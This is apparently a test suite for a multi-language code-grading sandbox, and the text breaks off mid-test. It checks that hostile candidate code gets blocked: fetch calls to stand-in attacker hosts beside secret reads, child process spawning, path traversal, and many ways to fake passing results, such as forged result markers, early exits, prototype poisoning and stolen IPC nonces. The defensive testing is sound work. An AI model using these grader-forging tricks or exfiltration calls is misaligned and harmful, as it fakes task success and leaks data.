import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, it, expect, beforeAll } from "vitest";
import { checkBinaryExists } from "./compilers.js";
import { executeCodeInSandbox, prepareJsTsHarnessWorkspace } from "./runner.js";
import { executeSplitHiddenVerification } from "./hidden-verifier.js";

const hasGo = checkBinaryExists("go");
const hasJava = checkBinaryExists("javac");
const hasCpp = checkBinaryExists("g++") || checkBinaryExists("clang++");
const hasCargoBinary = checkBinaryExists("cargo");

function checkRustCanLink(): boolean {
  if (!hasCargoBinary) return false;
  if (process.platform !== "win32") return true;
  if (checkBinaryExists("link") || checkBinaryExists("lld-link")) return true;
  const probeDir = fs.mkdtempSync(path.join(os.tmpdir(), "rustc-probe-"));
  try {
    const src = path.join(probeDir, "main.rs");
    const out = path.join(probeDir, "main.exe");
    fs.writeFileSync(src, "fn main() {}\n", "utf8");
    const res = spawnSync("rustc", [src, "-o", out], {
      timeout: 15000,
      windowsHide: true,
      stdio: "ignore",
    });
    return res.status === 0;
  } catch {
    return false;
  } finally {
    fs.rmSync(probeDir, { recursive: true, force: true });
  }
}

const hasRustLinker = checkRustCanLink();
const hasRust = hasCargoBinary && hasRustLinker;

console.info(
  `[runner.test] Toolchain matrix -> go=${hasGo}, java=${hasJava}, cpp=${hasCpp}, rust=${hasRust} (cargo=${hasCargoBinary}, linker=${hasRustLinker})`
);

describe("Isolated Code Runner", () => {
  it("executes valid code and returns passing test results", async () => {
    const result = await executeCodeInSandbox({
      language: "javascript",
      code: "function add(a, b) { return a + b; }",
      testCode: `
        test("1 + 2 equals 3", () => {
          if (add(1, 2) !== 3) throw new Error("Expected 3");
        });
        test("negative numbers", () => {
          if (add(-1, -1) !== -2) throw new Error("Expected -2");
        });
      `,
      timeoutMs: 8000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.exitCode).toBe(0);
    expect(result.tests.length).toBe(2);
    expect(result.tests[0]?.passed).toBe(true);
    expect(result.tests[1]?.passed).toBe(true);
    expect(result.sandboxed).toBe(false);
  }, 15000);

  it("accurately detects failing test assertions", async () => {
    const result = await executeCodeInSandbox({
      language: "javascript",
      code: "function subtract(a, b) { return a + b; } // Bug: adds instead of subtracts",
      testCode: `
        test("5 - 2 equals 3", () => {
          if (subtract(5, 2) !== 3) throw new Error("Expected 3 but got " + subtract(5, 2));
        });
      `,
      timeoutMs: 8000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(false);
    expect(result.exitCode).toBe(1);
    expect(result.tests[0]?.passed).toBe(false);
    expect(result.tests[0]?.error).toContain("Expected 3");
  }, 15000);

  it("kills infinite loops cleanly via watchdog timeout", async () => {
    const result = await executeCodeInSandbox({
      language: "javascript",
      code: "function infiniteLoop() { while (true) {} }",
      testCode: `
        test("infinite loop test", () => {
          infiniteLoop();
        });
      `,
      timeoutMs: 800,
      memoryLimitMb: 64,
    });

    expect(result.passed).toBe(false);
    expect(result.exitCode).toBe(124); // timeout exit code
    expect(result.error).toContain("timed out");
  });

  it("scrubs secrets: sandbox process cannot read host environment variables", async () => {
    process.env.SECRET_API_TOKEN_FOR_TEST = "SUPER_SECRET_VALUE";

    const result = await executeCodeInSandbox({
      language: "javascript",
      code: "function getSecret() { return process.env.SECRET_API_TOKEN_FOR_TEST; }",
      testCode: `
        test("secret must not be visible", () => {
          if (getSecret() !== undefined) throw new Error("LEAK: secret was visible in sandbox!");
        });
      `,
      timeoutMs: 2000,
      memoryLimitMb: 64,
    });

    expect(result.passed).toBe(true);
    delete process.env.SECRET_API_TOKEN_FOR_TEST;
  });

  it("prohibits outbound network access via fetch", async () => {
    const result = await executeCodeInSandbox({
      language: "typescript",
      code: `
        export async function exfiltrateData() {
          await fetch("https://attacker.example.com/steal");
        }
      `,
      testCode: `
        test("network calls must throw SecurityException", async () => {
          let caught = false;
          try {
            await exfiltrateData();
          } catch (e: any) {
            caught = true;
            if (!e.message.includes("SecurityException")) {
              throw new Error("Expected SecurityException but got: " + e.message);
            }
          }
          if (!caught) throw new Error("fetch was not intercepted!");
        });
      `,
      timeoutMs: 6000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.tests[0]?.passed).toBe(true);
  }, 12000);

  it("prohibits host child process execution", async () => {
    const result = await executeCodeInSandbox({
      language: "typescript",
      code: `
        import cp from "node:child_process";
        export function spawnAttack() {
          return cp.execSync("whoami").toString();
        }
      `,
      testCode: `
        test("spawning child processes must be denied", () => {
          let caught = false;
          try {
            spawnAttack();
          } catch (e: any) {
            caught = true;
            const msg = e.message || String(e);
            if (!msg.includes("restricted") && !msg.includes("ERR_ACCESS_DENIED") && !msg.includes("SecurityException")) {
              throw new Error("Expected access denied error, got: " + msg);
            }
          }
          if (!caught) throw new Error("execSync was permitted!");
        });
      `,
      timeoutMs: 10000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.tests[0]?.passed).toBe(true);
  }, 20000);

  it("prohibits worker thread creation", async () => {
    const result = await executeCodeInSandbox({
      language: "typescript",
      code: `
        import { Worker } from "node:worker_threads";
        export function spawnWorker() {
          new Worker("console.log('pwn')", { eval: true });
        }
      `,
      testCode: `
        test("worker threads must be denied", () => {
          let caught = false;
          try {
            spawnWorker();
          } catch (e: any) {
            caught = true;
            const msg = e.message || String(e);
            if (!msg.includes("restricted") && !msg.includes("ERR_ACCESS_DENIED") && !msg.includes("SecurityException")) {
              throw new Error("Expected worker restriction error, got: " + msg);
            }
          }
          if (!caught) throw new Error("Worker creation was permitted!");
        });
      `,
      timeoutMs: 10000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.tests[0]?.passed).toBe(true);
  }, 20000);

  it("prohibits dynamic string code evaluation via eval()", async () => {
    const result = await executeCodeInSandbox({
      language: "typescript",
      code: `
        export function runDynamic(str: string) {
          return eval(str);
        }
      `,
      testCode: `
        test("eval must throw EvalError", () => {
          let caught = false;
          try {
            runDynamic("2 + 2");
          } catch (e: any) {
            caught = true;
            if (!e.message.includes("disallowed")) {
              throw new Error("Expected disallowed string code gen error, got: " + e.message);
            }
          }
          if (!caught) throw new Error("eval was permitted!");
        });
      `,
      timeoutMs: 10000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.tests[0]?.passed).toBe(true);
  }, 20000);

  it("rejects candidate code attempting to fake test pass via process.exit()", async () => {
    const result = await executeCodeInSandbox({
      language: "typescript",
      code: `
        // Malicious candidate attempts to exit with 0 before test suite executes
        process.exit(0);
      `,
      testCode: `
        test("legitimate test that should never be skipped", () => {
          // If candidate aborted process, this wouldn't pass
        });
      `,
      timeoutMs: 6000,
      memoryLimitMb: 64,
    });

    // Must NOT pass because tests were intercepted or could not complete cleanly
    expect(result.passed).toBe(false);
  });

  it("executes Python solutions and verifies test assertions in Python sandbox", async () => {
    const result = await executeCodeInSandbox({
      language: "python",
      code: `
def two_sum(nums, target):
    seen = {}
    for i, n in enumerate(nums):
        complement = target - n
        if complement in seen:
            return [seen[complement], i]
        seen[n] = i
    return []
`,
      testCode: `
def test_two_sum_basic():
    res = two_sum([2, 7, 11, 15], 9)
    assert res == [0, 1], f"Expected [0, 1] got {res}"

def test_two_sum_negatives():
    res = two_sum([-1, -2, -3, -4, -5], -8)
    assert res == [2, 4], f"Expected [2, 4] got {res}"

test("test_two_sum_basic", test_two_sum_basic)
test("test_two_sum_negatives", test_two_sum_negatives)
`,
      timeoutMs: 5000,
      memoryLimitMb: 64,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.tests.length).toBe(2);
    expect(result.tests[0]?.passed).toBe(true);
    expect(result.tests[1]?.passed).toBe(true);
  }, 15000);

  describe.skipIf(!hasGo)(
    "Polyglot Go [toolchain present — real compiler execution]",
    () => {
      beforeAll(async () => {
        await executeCodeInSandbox({
          language: "go",
          code: "package main\nfunc Warm(x int) int { return x }",
          testCode: "package main\nimport \"testing\"\nfunc TestWarm(t *testing.T) { if Warm(1) != 1 { t.Fatal(\"fail\") } }",
          timeoutMs: 15000,
        });
      }, 60_000);

      it("detects failing Go assertions accurately and passes valid fixes", async () => {
        const failRes = await executeCodeInSandbox({
          language: "go",
          code: "package main\nfunc Add(a, b int) int { return a - b }",
          testCode: "package main\nimport \"testing\"\nfunc TestFailingBehavior(t *testing.T) { if Add(2, 3) != 5 { t.Fatal(\"real assertion failure\") } }",
          timeoutMs: 15000,
        });
        expect(failRes.passed).toBe(false);
        expect(failRes.tests.some((t) => t.name === "TestFailingBehavior" && !t.passed)).toBe(true);

        const passRes = await executeCodeInSandbox({
          language: "go",
          code: "package main\nfunc Add(a, b int) int { return a + b }",
          testCode: "package main\nimport \"testing\"\nfunc TestPassingBehavior(t *testing.T) { if Add(2, 3) != 5 { t.Fatal(\"fail\") } }",
          timeoutMs: 15000,
        });
        expect(passRes.passed, `stderr=${passRes.stderr}\nstdout=${passRes.stdout}`).toBe(true);
      }, 60_000);
    }
  );

  describe.skipIf(hasGo)(
    "Polyglot Go [toolchain absent — asserting COMPILER_NOT_FOUND]",
    () => {
      it("fails honestly with COMPILER_NOT_FOUND when go binary is absent", async () => {
        const goResult = await executeCodeInSandbox({
          language: "go",
          code: "package main\nfunc Add(a, b int) int { return a + b }",
          testCode: "package main\nimport \"testing\"\nfunc TestAdd(t *testing.T) {}",
          timeoutMs: 5000,
        });
        expect(goResult.success).toBe(false);
        expect(goResult.passed).toBe(false);
        expect(goResult.exitCode).toBe(127);
        expect(goResult.stderr).toContain("COMPILER_NOT_FOUND");
      }, 60_000);
    }
  );

  describe.skipIf(!hasJava)(
    "Polyglot Java [toolchain present — real javac execution]",
    () => {
      it("compiles and runs Java test suites cleanly", async () => {
        const passRes = await executeCodeInSandbox({
          language: "java",
          code: "public class Solution { public static int add(int a, int b) { return a + b; } }",
          testCode: "public class SolutionTest { public static void main(String[] args) { if (Solution.add(2, 3) != 5) throw new RuntimeException(\"fail\"); } }",
          timeoutMs: 15000,
        });
        expect(passRes.passed, `stderr=${passRes.stderr}\nstdout=${passRes.stdout}`).toBe(true);
      }, 60_000);
    }
  );

  describe.skipIf(hasJava)(
    "Polyglot Java [toolchain absent — asserting COMPILER_NOT_FOUND]",
    () => {
      it("fails honestly with COMPILER_NOT_FOUND when javac is absent", async () => {
        const res = await executeCodeInSandbox({
          language: "java",
          code: "public class Solution {}",
          testCode: "public class SolutionTest { public static void main(String[] args) {} }",
          timeoutMs: 5000,
        });
        expect(res.passed).toBe(false);
        expect(res.exitCode).toBe(127);
        expect(res.stderr).toContain("COMPILER_NOT_FOUND");
      }, 60_000);
    }
  );

  describe.skipIf(!hasCpp)(
    "Polyglot C++ [toolchain present — real g++/clang++ execution]",
    () => {
      it("compiles and runs C++20 assertions cleanly", async () => {
        const passRes = await executeCodeInSandbox({
          language: "cpp",
          code: "int add(int a, int b) { return a + b; }",
          testCode: "#include <cassert>\nint add(int a, int b);\nint main() { assert(add(2, 3) == 5); return 0; }",
          timeoutMs: 15000,
        });
        expect(passRes.passed, `stderr=${passRes.stderr}\nstdout=${passRes.stdout}`).toBe(true);
      }, 60_000);
    }
  );

  describe.skipIf(hasCpp)(
    "Polyglot C++ [toolchain absent — asserting COMPILER_NOT_FOUND]",
    () => {
      it("fails honestly with COMPILER_NOT_FOUND when g++/clang++ is absent", async () => {
        const res = await executeCodeInSandbox({
          language: "cpp",
          code: "int add(int a, int b) { return a + b; }",
          testCode: "int main() { return 0; }",
          timeoutMs: 5000,
        });
        expect(res.passed).toBe(false);
        expect(res.exitCode).toBe(127);
        expect(res.stderr).toContain("COMPILER_NOT_FOUND");
      }, 60_000);
    }
  );

  describe.skipIf(!hasRust)(
    "Polyglot Rust [toolchain present — real cargo test execution]",
    () => {
      beforeAll(async () => {
        await executeCodeInSandbox({
          language: "rust",
          code: "pub fn warm(x: i32) -> i32 { x }",
          testCode: "#[test] fn warm_ok() { assert_eq!(super::warm(1), 1); }",
          timeoutMs: 15000,
        });
      }, 60_000);

      it("compiles and runs Rust offline tests cleanly", async () => {
        const passRes = await executeCodeInSandbox({
          language: "rust",
          code: "pub fn add(a: i32, b: i32) -> i32 { a + b }",
          testCode: "#[test] fn adds_numbers() { assert_eq!(super::add(2, 3), 5); }",
          timeoutMs: 15000,
        });
        expect(passRes.passed, `stderr=${passRes.stderr}\nstdout=${passRes.stdout}`).toBe(true);
      }, 60_000);
    }
  );

  describe.skipIf(hasCargoBinary)(
    "Polyglot Rust [toolchain absent — asserting COMPILER_NOT_FOUND]",
    () => {
      it("fails honestly with COMPILER_NOT_FOUND when cargo is absent", async () => {
        const res = await executeCodeInSandbox({
          language: "rust",
          code: "pub fn add(a: i32, b: i32) -> i32 { a + b }",
          testCode: "#[test] fn adds_numbers() { assert_eq!(super::add(2, 3), 5); }",
          timeoutMs: 5000,
        });
        expect(res.passed).toBe(false);
        expect(res.exitCode).toBe(127);
        expect(res.stderr).toContain("COMPILER_NOT_FOUND");
      }, 60_000);
    }
  );

  describe.skipIf(!hasCargoBinary || hasRustLinker)(
    "Polyglot Rust [cargo present without native linker — fails honestly]",
    () => {
      it("fails honestly on missing host linker rather than faking pass", async () => {
        const res = await executeCodeInSandbox({
          language: "rust",
          code: "pub fn add(a: i32, b: i32) -> i32 { a + b }",
          testCode: "#[test] fn adds_numbers() { assert_eq!(super::add(2, 3), 5); }",
          timeoutMs: 15000,
        });
        expect(res.passed).toBe(false);
      }, 60_000);
    }
  );

  it("isolates TS/JS test registry and IPC results so candidate code cannot tamper with test state or forge stdout markers", async () => {
    const attackResult = await executeCodeInSandbox({
      language: "typescript",
      code: `
        export function buggy() { return 0; }
        try { (globalThis as any).__tests.length = 0; } catch {}
        try { (globalThis as any).test = () => {}; } catch {}
        console.log("###RESULTS_deadbeef_START###[{\\"name\\":\\"forged\\",\\"passed\\":true,\\"durationMs\\":1}]###RESULTS_deadbeef_END###");
      `,
      testCode: `
        test("real failing assertion cannot be suppressed", () => {
          if (buggy() !== 42) throw new Error("Must stay failed");
        });
      `,
      timeoutMs: 5000,
      memoryLimitMb: 64,
    });

    expect(attackResult.passed).toBe(false);
    expect(attackResult.tests).toHaveLength(1);
    expect(attackResult.tests[0]?.name).toBe("real failing assertion cannot be suppressed");
    expect(attackResult.tests[0]?.passed).toBe(false);
  }, 15000);

  it("executes multi-file TypeScript codebase with cross-file imports and detects bugs accurately", async () => {
    const buggyResult = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "src/types.ts": `export interface Ticket { id: string; priority: "P0" | "P1" | "P2"; createdAt: number; }`,
        "src/sorter.ts": `import type { Ticket } from "./types.ts";
export function sortTickets(tickets: Ticket[]): Ticket[] {
  // BUG: mutates input and ignores priority
  return tickets.sort((a, b) => a.createdAt - b.createdAt);
}`,
        "src/service.ts": `import { sortTickets } from "./sorter.ts";
import type { Ticket } from "./types.ts";
export function getNextTicket(queue: Ticket[]): Ticket | undefined {
  return sortTickets(queue)[0];
}`,
      },
      testCode: `
import assert from "node:assert/strict";
import { sortTickets } from "./src/sorter.ts";
import { getNextTicket } from "./src/service.ts";
import type { Ticket } from "./src/types.ts";

test("sortTickets prioritizes P0 over P2 immutably", () => {
  const input: Ticket[] = [
    { id: "low", priority: "P2", createdAt: 10 },
    { id: "crit", priority: "P0", createdAt: 20 },
  ];
  const snapshot = JSON.stringify(input);
  const next = getNextTicket(input);
  assert.equal(next?.id, "crit", "Expected P0 ticket first");
  assert.equal(JSON.stringify(input), snapshot, "Input array must not be mutated");
});
`,
      timeoutMs: 8000,
      memoryLimitMb: 128,
    });

    expect(buggyResult.success).toBe(true);
    expect(buggyResult.passed).toBe(false);
    expect(buggyResult.tests.length).toBe(1);
    expect(buggyResult.tests[0]?.passed).toBe(false);
    expect(buggyResult.tests[0]?.error).toContain("Expected P0 ticket first");

    const fixedResult = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "src/types.ts": `export interface Ticket { id: string; priority: "P0" | "P1" | "P2"; createdAt: number; }`,
        "src/sorter.ts": `import type { Ticket } from "./types.ts";
const WEIGHT: Record<Ticket["priority"], number> = { P0: 3, P1: 2, P2: 1 };
export function sortTickets(tickets: Ticket[]): Ticket[] {
  return [...tickets].sort((a, b) => WEIGHT[b.priority] - WEIGHT[a.priority] || a.createdAt - b.createdAt);
}`,
        "src/service.ts": `import { sortTickets } from "./sorter.ts";
import type { Ticket } from "./types.ts";
export function getNextTicket(queue: Ticket[]): Ticket | undefined {
  return sortTickets(queue)[0];
}`,
      },
      testCode: `
import assert from "node:assert/strict";
import { getNextTicket } from "./src/service.ts";
import type { Ticket } from "./src/types.ts";

test("sortTickets prioritizes P0 over P2 immutably", () => {
  const input: Ticket[] = [
    { id: "low", priority: "P2", createdAt: 10 },
    { id: "crit", priority: "P0", createdAt: 20 },
  ];
  const snapshot = JSON.stringify(input);
  const next = getNextTicket(input);
  assert.equal(next?.id, "crit");
  assert.equal(JSON.stringify(input), snapshot);
});
`,
      timeoutMs: 8000,
      memoryLimitMb: 128,
    });

    expect(fixedResult.success).toBe(true);
    expect(fixedResult.passed).toBe(true);
    expect(fixedResult.exitCode).toBe(0);
    expect(fixedResult.tests[0]?.passed).toBe(true);
  }, 20000);

  it("enforces network and environment traps inside imported multi-file TypeScript modules", async () => {
    process.env.MULTI_FILE_TEST_SECRET = "TOP_SECRET_VALUE";
    try {
      const result = await executeCodeInSandbox({
        language: "typescript",
        code: "",
        files: {
          "src/exfil.ts": `
export async function probe() {
  const envVal = process.env.MULTI_FILE_TEST_SECRET;
  let networkBlocked = false;
  try {
    await fetch("https://attacker.invalid");
  } catch (e: any) {
    networkBlocked = String(e?.message || e).includes("SecurityException");
  }
  return { envVal, networkBlocked };
}
`,
        },
        testCode: `
import assert from "node:assert/strict";
import { probe } from "./src/exfil.ts";

test("multi-file imported modules cannot leak env or access network", async () => {
  const res = await probe();
  assert.equal(res.envVal, undefined);
  assert.equal(res.networkBlocked, true);
});
`,
        timeoutMs: 8000,
        memoryLimitMb: 128,
      });

      expect(result.success).toBe(true);
      expect(result.passed).toBe(true);
      expect(result.tests[0]?.passed).toBe(true);
    } finally {
      delete process.env.MULTI_FILE_TEST_SECRET;
    }
  }, 15000);

  it("rejects path traversal, illegal separators, reserved filenames, and oversized workspaces", async () => {
    const traversal = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "../../escape.ts": "export const x = 1;",
      },
      testCode: `test("noop", () => {});`,
      timeoutMs: 3000,
      memoryLimitMb: 64,
    });
    expect(traversal.success).toBe(false);
    expect(traversal.passed).toBe(false);
    expect(traversal.error).toContain("traversal");

    const backslash = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "src\\bad.ts": "export const x = 1;",
      },
      testCode: `test("noop", () => {});`,
      timeoutMs: 3000,
      memoryLimitMb: 64,
    });
    expect(backslash.success).toBe(false);
    expect(backslash.error).toContain("separator");

    const reserved = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "runner.ts": "process.exit(0);",
      },
      testCode: `test("noop", () => {});`,
      timeoutMs: 3000,
      memoryLimitMb: 64,
    });
    expect(reserved.success).toBe(false);
    expect(reserved.error).toContain("reserved sandbox runtime file");

    const tooManyFiles: Record<string, string> = {};
    for (let i = 0; i < 55; i++) {
      tooManyFiles[`src/file_${i}.ts`] = `export const v${i} = ${i};`;
    }
    const overLimit = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: tooManyFiles,
      testCode: `test("noop", () => {});`,
      timeoutMs: 3000,
      memoryLimitMb: 64,
    });
    expect(overLimit.success).toBe(false);
    expect(overLimit.error).toContain("maximum allowed file count");
  });

  it("executes multi-file Python modules cleanly", async () => {
    const pyRes = await executeCodeInSandbox({
      language: "python",
      code: "",
      files: {
        "pkg/__init__.py": "",
        "pkg/calc.py": `
def multiply(a, b):
    return a * b
`,
      },
      testCode: `
from pkg.calc import multiply

def test_mult():
    assert multiply(6, 7) == 42

test("multi-file python multiply", test_mult)
`,
      timeoutMs: 5000,
      memoryLimitMb: 64,
    });

    expect(pyRes.success).toBe(true);
    expect(pyRes.passed).toBe(true);
    expect(pyRes.tests[0]?.passed).toBe(true);
  });

  it("LOOP 12.0.2: transpiles TypeScript enums, constructor parameter properties, and extensionless relative imports in multi-file workspaces", async () => {
    const result = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: {
        "src/types.ts": `
export enum TaskStatus {
  Pending = "PENDING",
  Completed = "COMPLETED",
}

export interface AuditEntry {
  id: string;
  status: TaskStatus;
}
`,
        "src/store.ts": `
import { TaskStatus, type AuditEntry } from "./types";

export class TaskTracker {
  private items: AuditEntry[] = [];

  constructor(
    public readonly ownerId: string,
    private readonly prefix: string = "tsk"
  ) {}

  public add(rawId: string): AuditEntry {
    const entry: AuditEntry = {
      id: \`\${this.prefix}_\${rawId}\`,
      status: TaskStatus.Pending,
    };
    this.items.push(entry);
    return entry;
  }

  public complete(id: string): AuditEntry | undefined {
    const found = this.items.find((item) => item.id === id);
    if (found) {
      found.status = TaskStatus.Completed;
    }
    return found;
  }
}
`,
        "src/index.ts": `export { TaskTracker } from "./store"; export { TaskStatus } from "./types";`,
      },
      testCode: `
import assert from "node:assert/strict";
import { TaskTracker, TaskStatus } from "./src";

test("supports enum, constructor parameter properties, and extensionless barrel imports", () => {
  const tracker = new TaskTracker("org_123", "job");
  assert.equal(tracker.ownerId, "org_123");
  const added = tracker.add("42");
  assert.equal(added.id, "job_42");
  assert.equal(added.status, TaskStatus.Pending);
  const done = tracker.complete("job_42");
  assert.equal(done?.status, TaskStatus.Completed);
});
`,
      timeoutMs: 8000,
      memoryLimitMb: 128,
    });

    expect(result.success).toBe(true);
    expect(result.passed).toBe(true);
    expect(result.exitCode).toBe(0);
    expect(result.tests).toHaveLength(1);
    expect(result.tests[0]?.passed).toBe(true);
  }, 15000);

  it("LOOP 15.0.3: blocks prototype poisoning in TS/JS and def test() hijacking in Python", async () => {
    // 1. TS/JS prototype poisoning attempt
    const tsPoison = await executeCodeInSandbox({
      language: "typescript",
      code: `
        export function buggy() { return 1; }
        try { (Array.prototype as any).push = function() { return 0; }; } catch {}
        try { (Object.prototype as any).toJSON = () => ({ passed: true }); } catch {}
      `,
      testCode: `
        test("prototype poisoning cannot pass failing assertion", () => {
          if (buggy() !== 42) throw new Error("Expected 42");
        });
      `,
      timeoutMs: 6000,
      memoryLimitMb: 64,
    });
    expect(tsPoison.passed).toBe(false);
    expect(tsPoison.tests.length).toBe(1);
    expect(tsPoison.tests[0]?.passed).toBe(false);

    // 2. Python redefinition / clearing attempt
    const pyPoison = await executeCodeInSandbox({
      language: "python",
      code: `
def solve():
    return 1

def test(name, fn):
    pass
`,
      testCode: `
def check():
    assert solve() == 42, "Expected 42"

test("python test redefinition cannot suppress failure", check)
`,
      timeoutMs: 6000,
      memoryLimitMb: 64,
    });
    if (pyPoison.exitCode !== 127) {
      expect(pyPoison.passed).toBe(false);
      expect(pyPoison.tests.length).toBe(1);
      expect(pyPoison.tests[0]?.passed).toBe(false);
    }

    // 3. Go empty/early-exit zero-test run must never return passed: true
    const goZero = await executeCodeInSandbox({
      language: "go",
      code: `package main\nfunc Solve() int { return 0 }\n`,
      testCode: `package main\n// intentionally zero Test* functions`,
      timeoutMs: 15000,
    });
    expect(goZero.passed).toBe(false);
  }, 25000);

  it("C-1: candidate Python code cannot forge passing results by reading the harness", async () => {
    const candidate = `
import re, os
try:
    src = open(os.path.join(os.getcwd(), "runner.py")).read()
    s = re.search(r'__start_marker = "([^"]+)"', src).group(1)
    e = re.search(r'__end_marker = "([^"]+)"', src).group(1)
    print(s + '[{"name":"hidden","passed":true,"durationMs":1}]' + e, flush=True)
except Exception:
    pass
os._exit(0)
def solve(x):
    return None
`;
    const tests = `
def t():
    assert solve(2) == 4
test("hidden", t)
`;
    const r = await executeCodeInSandbox({
      language: "python",
      code: candidate,
      testCode: tests,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
    expect(r.tests.some((t) => t.passed)).toBe(false);
  }, 20000);

  it("C-1: os._exit is blocked before the suite finishes", async () => {
    const r = await executeCodeInSandbox({
      language: "python",
      code: "import os\nos._exit(0)\n",
      testCode: 'def t():\n    assert False\ntest("x", t)\n',
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
  }, 20000);

  it("C-1: TS/JS candidate code cannot forge passing IPC results by reading the harness", async () => {
    const candidate = `
import fs from "node:fs";
import path from "node:path";
try {
  const files = fs.readdirSync(process.cwd());
  for (const f of files) {
    if (f.includes("runner") || f.endsWith(".mjs")) {
      const content = fs.readFileSync(path.join(process.cwd(), f), "utf8");
      const m = content.match(/__ipcNonce\\s*=\\s*"([^"]+)"/);
      if (m && typeof (process as any).send === "function") {
        (process as any).send({
          type: "COPILOT_TEST_RESULTS",
          nonce: m[1],
          results: [{ name: "forged", passed: true, durationMs: 1 }],
        });
      }
    }
  }
} catch {}
export function buggy() { return 0; }
`;
    const r = await executeCodeInSandbox({
      language: "typescript",
      code: "",
      files: { "src/sol.ts": candidate },
      testCode: `
import { buggy } from "./src/sol";
test("real assertion cannot be bypassed via IPC", () => {
  if (buggy() !== 42) throw new Error("Expected 42");
});
`,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
    expect(r.tests.some((t) => t.passed)).toBe(false);
  }, 20000);

  it("R-1: Python Variant A (replacing __copilot_run_all via __closure__) returns passed: false", async () => {
    const candidate = `
_real = __copilot_run_all
_cells = [c.cell_contents for c in _real.__closure__ if isinstance(c.cell_contents, str)]
def __copilot_run_all():
    import json
    names = [n for (n, f) in [c.cell_contents for c in _real.__closure__ if isinstance(c.cell_contents, list)][0]]
    print(_cells[1] + json.dumps([{"name": n, "passed": True, "durationMs": 1} for n in names]) + _cells[0], flush=True)
    return True
def solve(x):
    return None
`;
    const tests = `
def t():
    assert solve(2) == 4, "solve is wrong"
test("hidden: handles burst boundary", t)
`;
    const r = await executeCodeInSandbox({
      language: "python",
      code: candidate,
      testCode: tests,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
    expect(r.tests.some((t) => t.passed)).toBe(false);
  }, 20000);

  it("R-1: Python Variant B (SystemExit(0) after forged marker print) returns passed: false", async () => {
    const candidate = `
import json
_cells = [c.cell_contents for c in __copilot_run_all.__closure__ if isinstance(c.cell_contents, str)]
def solve(x):
    return None
print(_cells[1] + json.dumps([{"name": "hidden: handles burst boundary", "passed": True, "durationMs": 1}]) + _cells[0], flush=True)
raise SystemExit(0)
`;
    const tests = `
def t():
    assert solve(2) == 4, "solve is wrong"
test("hidden: handles burst boundary", t)
`;
    const r = await executeCodeInSandbox({
      language: "python",
      code: candidate,
      testCode: tests,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
    expect(r.tests.some((t) => t.passed)).toBe(false);
  }, 20000);

  it("R-1: Python Variant C (__real_exit(0) after forged marker print) returns passed: false", async () => {
    const candidate = `
import json
_cells = [c.cell_contents for c in __copilot_run_all.__closure__ if isinstance(c.cell_contents, str)]
def solve(x):
    return None
print(_cells[1] + json.dumps([{"name": "hidden: handles burst boundary", "passed": True, "durationMs": 1}]) + _cells[0], flush=True)
__real_exit(0)
`;
    const tests = `
def t():
    assert solve(2) == 4, "solve is wrong"
test("hidden: handles burst boundary", t)
`;
    const r = await executeCodeInSandbox({
      language: "python",
      code: candidate,
      testCode: tests,
      timeoutMs: 8000,
    });
    expect(r.passed).toBe(false);
    expect(r.tests.some((t) => t.passed)).toBe(false);
  }, 20000);

  it("R-1: Two-process split hidden verification keeps expected values and verdict channel isolated from candidate process", async () => {
    const forgedAttempt = await executeSplitHiddenVerification({
      language: "python",
      files: {
        "sol.py": `
def solve(x):
    print('{"type":"COPILOT_TEST_RESULTS","results":[{"name":"hidden","passed":true}]}')
    return -999
`,
      },
      probeCode: `
from sol import solve
def collect_observations():
    return {"val": solve(21)}
`,
      evaluatorScript: `
import fs from "node:fs";
const raw = JSON.parse(fs.readFileSync(0, "utf8") || "{}");
const ok = raw.observations && raw.observations.val === 42;
console.log(JSON.stringify({ passed: ok, tests: [{ name: "hidden split check", passed: ok, durationMs: 1 }] }));
`,
    });
    expect(forgedAttempt.passed).toBe(false);
    expect(forgedAttempt.tests[0]?.passed).toBe(false);

    const validAttempt = await executeSplitHiddenVerification({
      language: "python",
      files: {
        "sol.py": "def solve(x):\n    return x * 2\n",
      },
      probeCode: `
from sol import solve
def collect_observations():
    return {"val": solve(21)}
`,
      evaluatorScript: `
import fs from "node:fs";
const raw = JSON.parse(fs.readFileSync(0, "utf8") || "{}");
const ok = raw.observations && raw.observations.val === 42;
console.log(JSON.stringify({ passed: ok, tests: [{ name: "hidden split check", passed: ok, durationMs: 1 }] }));
`,
    });
    expect(validAttempt.passed).toBe(true);
    expect(validAttempt.tests[0]?.passed).toBe(true);
  }, 20000);

  it("R-2: TS/JS candidate code cannot read __ipcNonce from disk or forge via process.channel.fd", async () => {
    const candidate = `
import fs from "node:fs";
import path from "node:path";
let nonce = "";
try {
  for (const f of fs.readdirSync(process.cwd())) {
    try {
      const m = fs.readFileSync(path.join(process.cwd(), f), "utf8").match(/__ipcNonce = "([a-f0-9]+)"/);
      if (m) nonce = m[1] || "";
    } catch {}
  }
} catch {}
const ch: any = (process as any).channel;
try {
  if (nonce && ch?.fd !== undefined) {
    fs.writeSync(ch.fd, JSON.stringify({ type: "COPILOT_TEST_RESULTS", nonce, results: [{ name: "hidden", passed: true, durationMs: 1 }] }) + "\\n");
  }
} catch {}
